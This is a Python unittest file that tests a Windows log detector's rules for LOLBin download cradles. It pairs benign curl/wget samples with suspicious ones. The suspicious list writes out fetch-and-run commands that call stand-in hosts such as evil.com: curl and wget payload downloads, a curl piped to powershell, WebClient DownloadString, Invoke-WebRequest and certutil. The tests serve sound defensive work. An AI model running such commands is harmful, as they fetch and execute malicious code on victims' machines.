"""
Regression tests for Windows Log Threat Detector LOLBin download cradle rules.
Tests both suspicious download cradles and benign commands to prevent false positives.
"""

import unittest
from windows_log_detector import LOLBIN_RULES, WindowsLogThreatDetector, NormalizedEvent

class TestLOLBinDownloadRules(unittest.TestCase):
    def setUp(self):
        self.detector = WindowsLogThreatDetector()

    def test_benign_curl_and_wget_not_flagged(self):
        """Benign curl/wget usage must NOT trigger Download Cradle (T1105) alerts."""
        benign_samples = [
            "User executed curl to check local health endpoint",
            "curl http://localhost:8000/health",
            "curl -I https://api.internal.corp/status",
            "GET /api/curl/test HTTP/1.1",
            "Documentation: use curl to query the REST endpoint",
            "wget --spider http://internal-service/ping",
            "curl -X GET http://127.0.0.1:5001/api/health",
            "curl -H 'Accept: application/json' http://127.0.0.1:3000",
        ]

        for sample in benign_samples:
            event = NormalizedEvent(
                record_id=1,
                event_id="4688",
                process_name="curl.exe",
                command_line=sample,
                message=sample,
            )
            report = self.detector.detect([event], "test.log")
            download_findings = [
                f for f in report["findings"]
                if f["rule_id"] == "WIN-CMD-T1105" or "Download Cradle" in f["title"]
            ]
            self.assertEqual(
                len(download_findings), 0,
                f"Benign sample should NOT trigger T1105: '{sample}'"
            )

    def test_suspicious_curl_and_wget_flagged(self):
        """Malicious ingress transfer attempts MUST trigger Download Cradle (T1105) alerts."""
        suspicious_samples = [
            "curl -O http://evil.com/malware.exe",
            "curl http://attacker.com/payload.ps1 -o C:\\Windows\\Temp\\payload.ps1",
            "curl -s https://malicious.org/script.ps1 | powershell",
            "cmd.exe /c curl -s http://evil.org/drop.bat -o drop.bat",
            "wget http://c2.server.com/beacon.dll -O /tmp/beacon.dll",
            "curl.exe -s http://bad.com/stage2.bin",
            "powershell (New-Object Net.WebClient).DownloadString('http://evil.com/a')",
            "Invoke-WebRequest -Uri http://evil.com/payload -OutFile payload.exe",
            "certutil -urlcache -split -f http://evil.com/test.exe test.exe",
        ]

        for sample in suspicious_samples:
            event = NormalizedEvent(
                record_id=1,
                event_id="4688",
                process_name="cmd.exe",
                command_line=sample,
                message=sample,
            )
            report = self.detector.detect([event], "test.log")
            threat_rule_ids = [f["rule_id"] for f in report["findings"]]
            self.assertTrue(
                any(r in {"WIN-CMD-T1105", "WIN-CMD-T1059.001"} for r in threat_rule_ids),
                f"Suspicious sample MUST trigger detection: '{sample}'"
            )

if __name__ == "__main__":
    unittest.main()
